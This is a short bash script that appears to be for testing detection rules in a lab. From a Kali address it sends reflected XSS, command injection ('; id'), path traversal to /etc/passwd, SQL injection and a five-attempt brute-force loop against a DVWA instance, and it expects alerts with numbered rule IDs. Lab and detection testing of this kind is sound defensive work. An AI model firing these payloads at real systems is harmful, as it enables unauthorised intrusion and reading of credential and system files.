#!/usr/bin/env bash
# web_attacks.sh
# Purpose: the five web attacks from the analyst address (192.168.50.10).
# Covers: XSS (100021), command injection (100022), file inclusion (100023),
#         SQL injection (100020), and web brute force (100024 via 100025).
# Requirements: run on Kali. DVWA_SESSION must hold a current DVWA PHPSESSID.
# Usage:  export DVWA_SESSION='<SESSION>'
#         ./web_attacks.sh
set -u

: "${DVWA_SESSION:?Set DVWA_SESSION first: export DVWA_SESSION='<SESSION>'}"

DVWA="http://192.168.50.20/DVWA"
COOKIE="PHPSESSID=${DVWA_SESSION}; security=low"
ANALYST="192.168.50.10"

echo "XSS (100021)"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/xss_r/" \
  --data-urlencode 'name=<script>alert(1)</script>' -b "$COOKIE"

echo "Command injection (100022)"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/exec/" \
  --data-urlencode 'ip=127.0.0.1; id' --data-urlencode 'Submit=Submit' -b "$COOKIE"

echo "File inclusion (100023)"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/fi/" \
  --data-urlencode 'page=../../../../etc/passwd' -b "$COOKIE"

echo "SQL injection (100020)"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/sqli/" \
  --data-urlencode "id=1' OR '1'='1" --data-urlencode 'Submit=Submit' -b "$COOKIE"

echo "Web brute force burst (100024), five attempts"
for i in 1 2 3 4 5; do
  curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/brute/" \
    --data-urlencode "username=admin" --data-urlencode "password=wrong$i" \
    --data-urlencode "Login=Login" -b "$COOKIE"
done

echo "Done. Expect one new 100024 alert after the fifth attempt."
